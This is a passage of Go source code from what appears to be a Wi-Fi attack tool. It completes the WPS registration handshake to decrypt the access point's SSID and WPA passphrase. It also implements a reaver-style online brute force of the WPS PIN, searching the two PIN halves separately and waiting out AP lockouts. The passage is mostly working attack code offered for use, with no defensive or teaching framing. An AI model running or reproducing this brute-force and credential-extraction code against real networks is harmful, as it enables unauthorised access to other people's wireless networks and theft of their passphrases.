			return nil, ctx.Err()
		}
		if errors.Is(err, errTimeout) {
			return nil, fmt.Errorf("%w: no WSC M5", ErrWPSRejectedFirstHalf)
		}
		return nil, fmt.Errorf("no WSC M5: %w", err)
	}
	if m5F.opcode == WSCOpNack {
		if code, ok := wpsConfigError(m5F.wsc); ok && code == 15 {
			return nil, fmt.Errorf("%w (config error %d after M4)", ErrWPSSetupLocked, code)
		}
		return nil, fmt.Errorf("%w: AP sent WSC NACK after M4", ErrWPSRejectedFirstHalf)
	}
	if err := checkWPSAuthenticator(m4, m5F.wsc, authKey); err != nil {
		return nil, err
	}
	m5Attrs, err := parseWPSAttrs(m5F.wsc)
	if err != nil {
		return nil, err
	}
	if mt := m5Attrs[attrMsgType]; len(mt) != 1 || mt[0] != WPSMsgM5 {
		return nil, fmt.Errorf("expected WSC M5, got message %v", mt)
	}
	dec5, err := aesCBCDecrypt(keyWrapKey, m5Attrs[attrEncrSettings])
	if err != nil {
		return nil, err
	}
	if err := verifyKWA(dec5, authKey); err != nil {
		return nil, err
	}
	es1Attrs, err := parseWPSAttrs(dec5)
	if err != nil {
		return nil, err
	}
	if len(es1Attrs[attrESNonce1]) != WPSSecretNonceLen {
		return nil, errors.New("WSC M5 missing E-SNonce1")
	}

	// M6: R-SNonce2
	plain6 := buildPlainSettings(attrRSNonce2, s.rS2, authKey)
	enc6, err := wpsEncryptSettings(plain6, keyWrapKey)
	if err != nil {
		return nil, err
	}
	var m6 []byte
	m6 = append(m6, wpsAttr(attrVersion, []byte{WPSVersion})...)
	m6 = append(m6, wpsAttr(attrMsgType, []byte{WPSMsgM6})...)
	m6 = append(m6, wpsAttr(attrEnrolleeNonce, s.capture.ENonce)...)
	m6 = append(m6, wpsAttr(attrEncrSettings, enc6)...)
	m6Auth := hmacSHA256(authKey, append(append([]byte{}, m5F.wsc...), m6...))[:WPSAuthenticatorLen]
	m6 = append(m6, wpsAttr(attrAuthenticator, m6Auth)...)
	if err := c.sendWSC(m5F.id, WSCOpMsg, m6); err != nil {
		return nil, err
	}

	// M7 from AP: contains encrypted AP settings incl. the WPA passphrase.
	m7F, err := c.waitEAP(ctx, timeout, func(f *wpsEAPFrame) bool {
		return f.opcode == WSCOpNack || wpsMessageType(f) == WPSMsgM7
	})
	if err != nil {
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		if errors.Is(err, errTimeout) {
			return nil, fmt.Errorf("%w: no WSC M7", ErrWPSRejectedSecondHalf)
		}
		return nil, fmt.Errorf("no WSC M7: %w", err)
	}
	if m7F.opcode == WSCOpNack {
		if code, ok := wpsConfigError(m7F.wsc); ok && code == 15 {
			return nil, fmt.Errorf("%w (config error %d after M6)", ErrWPSSetupLocked, code)
		}
		return nil, fmt.Errorf("%w: AP sent WSC NACK after M6", ErrWPSRejectedSecondHalf)
	}
	if err := checkWPSAuthenticator(m6, m7F.wsc, authKey); err != nil {
		return nil, err
	}
	m7Attrs, err := parseWPSAttrs(m7F.wsc)
	if err != nil {
		return nil, err
	}
	if mt := m7Attrs[attrMsgType]; len(mt) != 1 || mt[0] != WPSMsgM7 {
		return nil, fmt.Errorf("expected WSC M7, got message %v", mt)
	}
	dec7, err := aesCBCDecrypt(keyWrapKey, m7Attrs[attrEncrSettings])
	if err != nil {
		return nil, err
	}
	if err := verifyKWA(dec7, authKey); err != nil {
		return nil, err
	}
	cred, err := parseWPSAttrs(dec7)
	if err != nil {
		return nil, err
	}
	res := &WPSResult{
		PIN:  pin,
		SSID: string(cred[attrSSID]),
		PSK:  string(cred[attrNetworkKey]),
	}
	if v := cred[attrAuthType]; len(v) == 2 {
		res.AuthType = binary.BigEndian.Uint16(v)
	}
	if v := cred[attrEncrType]; len(v) == 2 {
		res.EncrType = binary.BigEndian.Uint16(v)
	}
	if res.SSID == "" {
		res.SSID = c.ESSID
	}

	// M8: send the AP settings back (Registrar is a station, so these are
	// bare attributes as expected by wps_process_ap_settings_e).
	if len(cred[attrSSID]) > 0 {
		var settings []byte
		for _, id := range []uint16{attrSSID, attrMACAddr, attrAuthType, attrEncrType, attrNetworkKey} {
			if v, ok := cred[id]; ok && len(v) > 0 {
				settings = append(settings, wpsAttr(id, v)...)
			}
		}
		kwa := hmacSHA256(authKey, settings)[:WPSKwaLen]
		settings = append(settings, wpsAttr(attrKeyWrapAuth, kwa)...)
		enc8, err := wpsEncryptSettings(settings, keyWrapKey)
		if err != nil {
			return nil, err
		}
		var m8 []byte
		m8 = append(m8, wpsAttr(attrVersion, []byte{WPSVersion})...)
		m8 = append(m8, wpsAttr(attrMsgType, []byte{WPSMsgM8})...)
		m8 = append(m8, wpsAttr(attrEnrolleeNonce, s.capture.ENonce)...)
		m8 = append(m8, wpsAttr(attrEncrSettings, enc8)...)
		m8Auth := hmacSHA256(authKey, append(append([]byte{}, m7F.wsc...), m8...))[:WPSAuthenticatorLen]
		m8 = append(m8, wpsAttr(attrAuthenticator, m8Auth)...)
		if err := c.sendWSC(m7F.id, WSCOpMsg, m8); err != nil {
			return nil, err
		}
		// Best effort: the credentials are already recovered from M7.
		doneTimeout := time.Second
		if timeout < doneTimeout {
			doneTimeout = timeout
		}
		if done, err := c.waitEAP(ctx, doneTimeout, func(f *wpsEAPFrame) bool {
			return f.opcode == WSCOpDone || f.opcode == WSCOpNack
		}); err != nil {
			c.debug("wps: no WSC_Done after M8: %v", err)
		} else if done.opcode == WSCOpNack {
			c.debug("wps: AP sent NACK after M8")
		} else {
			c.debug("wps: enrollment completed (WSC_Done)")
		}
	}
	return res, nil
}

// WPSBruteOptions controls the online exhaustive WPS PIN search.
type WPSBruteOptions struct {
	// Retries is how many times a candidate is retried when the exchange fails
	// with a transport error instead of an explicit WSC NACK. Negative values
	// are treated as zero.
	Retries int
	// Delay is slept between PIN candidates (and before retries).
	Delay time.Duration
	// LockDelay is how long to wait when the AP reports WPS setup locked
	// before retrying the same candidate. Zero aborts on lockout.
	LockDelay time.Duration
	// ProgressEvery controls how often OnProgress is called for the numeric
	// first/second-half loops. Zero or negative disables periodic progress.
	ProgressEvery int
	// OnProgress receives periodic progress and the first-half-found event.
	// phase is "first", "second" or "first-found".
	OnProgress func(phase string, index, total, attempts int, candidate string, elapsed time.Duration)
	// Log, if set, receives status messages.
	Log func(format string, args ...any)
}

func (o *WPSBruteOptions) logf(format string, args ...any) {
	if o.Log != nil {
		o.Log(format, args...)
	}
}

func wpsPINFromHalves(first4, second3 string) string {
	var n uint32
	for i := 0; i < len(first4); i++ {
		n = n*10 + uint32(first4[i]-'0')
	}
	for i := 0; i < len(second3); i++ {
		n = n*10 + uint32(second3[i]-'0')
	}
	return first4 + second3 + fmt.Sprintf("%d", wpsPinChecksum(n))
}

func sleepWithContext(ctx context.Context, d time.Duration) error {
	if d <= 0 {
		select {
		case <-ctx.Done():
			return ctx.Err()
		default:
			return nil
		}
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-ctx.Done():
		return ctx.Err()
	case <-timer.C:
		return nil
	}
}

func (c *WPSClient) bruteAttempt(ctx context.Context, pin string, timeout time.Duration, opts WPSBruteOptions, attempts *int) (*WPSResult, error) {
	retries := opts.Retries
	if retries < 0 {
		retries = 0
	}
	retriesLeft := retries
	for {
		if err := ctx.Err(); err != nil {
			return nil, err
		}
		*attempts++
		res, err := c.Enroll(ctx, pin, timeout)
		if err == nil {
			return res, nil
		}
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		if errors.Is(err, ErrWPSSetupLocked) {
			if opts.LockDelay <= 0 {
				return nil, err
			}
			opts.logf("wifi.wps: %v; waiting %s before retrying %s", err, opts.LockDelay, pin)
			if err := sleepWithContext(ctx, opts.LockDelay); err != nil {
				return nil, err
			}
			continue
		}
		if errors.Is(err, ErrWPSRejectedFirstHalf) || errors.Is(err, ErrWPSRejectedSecondHalf) {
			return nil, err
		}
		if retriesLeft <= 0 {
			return nil, err
		}
		retriesLeft--
		opts.logf("wifi.wps: attempt %s failed: %v (retry %d/%d)", pin, err, retries-retriesLeft, retries)
		if err := sleepWithContext(ctx, opts.Delay); err != nil {
			return nil, err
		}
	}
}

// BrutePIN runs the online exhaustive WPS PIN search, reaver style: it first
// tries all 10,000 possible first halves using a fixed second half, then the
// 1,000 possible second-half prefixes for the accepted first half. Each full
// PIN has the WPS checksum digit generated from its first seven digits.
func (c *WPSClient) BrutePIN(ctx context.Context, timeout time.Duration, opts WPSBruteOptions) (*WPSResult, error) {
	start := time.Now()
	attempts := 0
	const (
		totalFirst  = 10000
		totalSecond = 1000
	)
	report := func(force bool, phase string, index, total int, candidate string) {
		if opts.OnProgress == nil {
			return
		}
		if !force && (opts.ProgressEvery <= 0 || index%opts.ProgressEvery != 0) {
			return
		}
		opts.OnProgress(phase, index, total, attempts, candidate, time.Since(start))
	}

	firstHalf := ""
	for i := 0; i < totalFirst; i++ {
		first := fmt.Sprintf("%04d", i)
		pin := wpsPINFromHalves(first, "000")
		res, err := c.bruteAttempt(ctx, pin, timeout, opts, &attempts)
		if err == nil {
			return res, nil
		}
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		switch {
		case errors.Is(err, ErrWPSRejectedFirstHalf):
			report(false, "first", i+1, totalFirst, pin)
			if err := sleepWithContext(ctx, opts.Delay); err != nil {
				return nil, err
			}
		case errors.Is(err, ErrWPSRejectedSecondHalf):
			// M5 was received, so the first half matched; the fixed second
			// half "000" was rejected at M6.
			firstHalf = first
			opts.logf("wifi.wps: PIN first half %s accepted after %d attempts", firstHalf, attempts)
			report(true, "first-found", i+1, totalFirst, firstHalf)
			if err := sleepWithContext(ctx, opts.Delay); err != nil {
				return nil, err
			}
		default:
			return nil, err
		}
		if firstHalf != "" {
			break
		}
	}
	if firstHalf == "" {
		return nil, ErrWPSPINNotFound
	}

	for j := 0; j < totalSecond; j++ {
		if j == 0 {
			// The first-half phase already tried firstHalf + "000" and got a
			// second-half rejection; do not burn another attempt (and possibly
			// trigger AP lockout) on the same PIN.
			continue
		}
		second := fmt.Sprintf("%03d", j)
		pin := wpsPINFromHalves(firstHalf, second)
		res, err := c.bruteAttempt(ctx, pin, timeout, opts, &attempts)
		if err == nil {
			return res, nil
		}
		if ctx.Err() != nil {
			return nil, ctx.Err()
		}
		switch {
		case errors.Is(err, ErrWPSRejectedSecondHalf):
			report(false, "second", j+1, totalSecond, pin)
			if err := sleepWithContext(ctx, opts.Delay); err != nil {
				return nil, err
			}
		case errors.Is(err, ErrWPSRejectedFirstHalf):
			return nil, fmt.Errorf("wifi.wps: first PIN half %s rejected during second-half search: %w", firstHalf, err)
		default:
			return nil, err
		}
	}
	return nil, ErrWPSPINNotFound
}
